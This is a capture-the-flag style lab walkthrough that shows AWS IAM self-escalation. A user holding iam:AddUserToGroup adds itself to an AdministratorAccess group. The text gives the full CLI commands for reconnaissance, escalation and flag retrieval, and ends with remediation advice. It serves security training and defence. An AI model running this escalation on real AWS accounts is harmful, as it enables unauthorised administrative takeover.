# Guided Walkthrough: Self-Escalation via iam:AddUserToGroup

This scenario demonstrates a privilege escalation vulnerability where a user has permission to add themselves to an administrative group. The attacker can use the `iam:AddUserToGroup` permission to add themselves to a group with `AdministratorAccess`, thereby gaining full administrator permissions.

This is a particularly dangerous misconfiguration because it allows for self-escalation with a single API call. The vulnerability often occurs when administrators grant users the ability to manage group memberships without proper resource constraints, inadvertently allowing users to add themselves to privileged groups.

In real environments this pattern shows up when a platform or ops team wants to let users self-service their group memberships for non-sensitive groups, but the policy is written too broadly — leaving administrative groups within scope of the same permission.

## The Challenge

You start with credentials for `pl-prod-iam-013-to-admin-user`, a low-privilege IAM user. Your goal is to reach full administrator access in the AWS account.

The user has a single noteworthy permission: `iam:AddUserToGroup` on `*`. Somewhere in the account there is an IAM group with `AdministratorAccess` attached. If you can find it and add yourself to it, you win.

- **Start:** `arn:aws:iam::{account_id}:user/pl-prod-iam-013-to-admin-user`
- **Destination:** `arn:aws:iam::{account_id}:group/pl-prod-iam-013-to-admin-group`

## Reconnaissance

First, confirm who you are and establish a baseline of your current permissions:

```bash
export AWS_ACCESS_KEY_ID="<starting_access_key_id>"
export AWS_SECRET_ACCESS_KEY="<starting_secret_access_key>"
unset AWS_SESSION_TOKEN

aws sts get-caller-identity --query 'Arn' --output text
```

You should see `arn:aws:iam::{account_id}:user/pl-prod-iam-013-to-admin-user`. Now confirm that you do not currently have admin access:

```bash
aws ssm get-parameter --name /pathfinding-labs/flags/iam-013-to-admin --query 'Parameter.Value' --output text
```

This should fail with an `AccessDenied` error — you have no admin permissions yet.

Next, enumerate the IAM groups in the account. With `iam:ListGroups` you can discover candidate targets:

```bash
aws iam list-groups --query 'Groups[*].GroupName' --output text
```

Look for groups with names suggesting elevated permissions (e.g., "admin", "administrators", "superusers"). Then check what policies are attached to a suspect group:

```bash
aws iam list-attached-group-policies --group-name pl-prod-iam-013-to-admin-group
```

This reveals that `pl-prod-iam-013-to-admin-group` has the `AdministratorAccess` managed policy attached. That is your target.

## Exploitation

With reconnaissance complete, the actual exploitation is a single API call. Add yourself to the admin group:

```bash
aws iam add-user-to-group \
    --group-name pl-prod-iam-013-to-admin-group \
    --user-name pl-prod-iam-013-to-admin-user
```

The call returns no output on success. IAM group membership takes effect immediately, but policy propagation through the IAM evaluation engine can take up to 15 seconds. Wait a moment before testing.

## Verification

After waiting for propagation, confirm you now have administrative access:

```bash
aws ssm get-parameter --name /pathfinding-labs/flags/iam-013-to-admin --query 'Parameter.Value' --output text
```

This time the call succeeds. You can also confirm your group membership directly:

```bash
aws iam list-groups-for-user \
    --user-name pl-prod-iam-013-to-admin-user \
    --query 'Groups[*].GroupName' \
    --output text
```

You should see `pl-prod-iam-013-to-admin-group` in the output.

## Capture the Flag

Admin access isn't the finish line — the flag is. Every Pathfinding Labs scenario stores a flag in a well-known location, and retrieving it is how you prove the end-to-end attack worked. For `to-admin` scenarios like this one, the flag lives in AWS Systems Manager Parameter Store at a predictable path under `/pathfinding-labs/flags/`. Reading it requires `ssm:GetParameter` on that specific parameter, which the `AdministratorAccess` managed policy inherited through group membership provides implicitly.

Using your starting user credentials (which, thanks to the previous step, now inherit `AdministratorAccess` via group membership), read the flag:

```bash
aws ssm get-parameter \
    --name /pathfinding-labs/flags/iam-013-to-admin \
    --query 'Parameter.Value' \
    --output text
# flag{...}  — your scenario-specific flag value
```

The value printed is the flag you submit to complete the challenge. Its exact contents are deployment-specific (the default ships in `flags.default.yaml` in the repo root; vendors running hosted labs can swap in their own set via `plabs init --flag-file` or `plabs flags import`). The retrieval mechanism and path are identical across every `to-admin` scenario, so this same command works as the final step for any of them — only the scenario ID in the path changes.

## What Happened

You exploited a self-escalation vulnerability using a single `iam:AddUserToGroup` API call. The overly broad permission allowed you to add yourself to any group in the account — including one with `AdministratorAccess`. Once your user was a group member, you inherited all policies attached to that group.

This is a common finding in AWS environments where IAM policies are written without proper resource constraints. The fix is straightforward: scope `iam:AddUserToGroup` to specific non-privileged group ARNs using the `iam:ResourceTag` condition or explicit ARN allow-lists, and use SCPs to prevent adding users to groups with administrative policies. In practice, self-service group membership management should never extend to groups with elevated permissions.
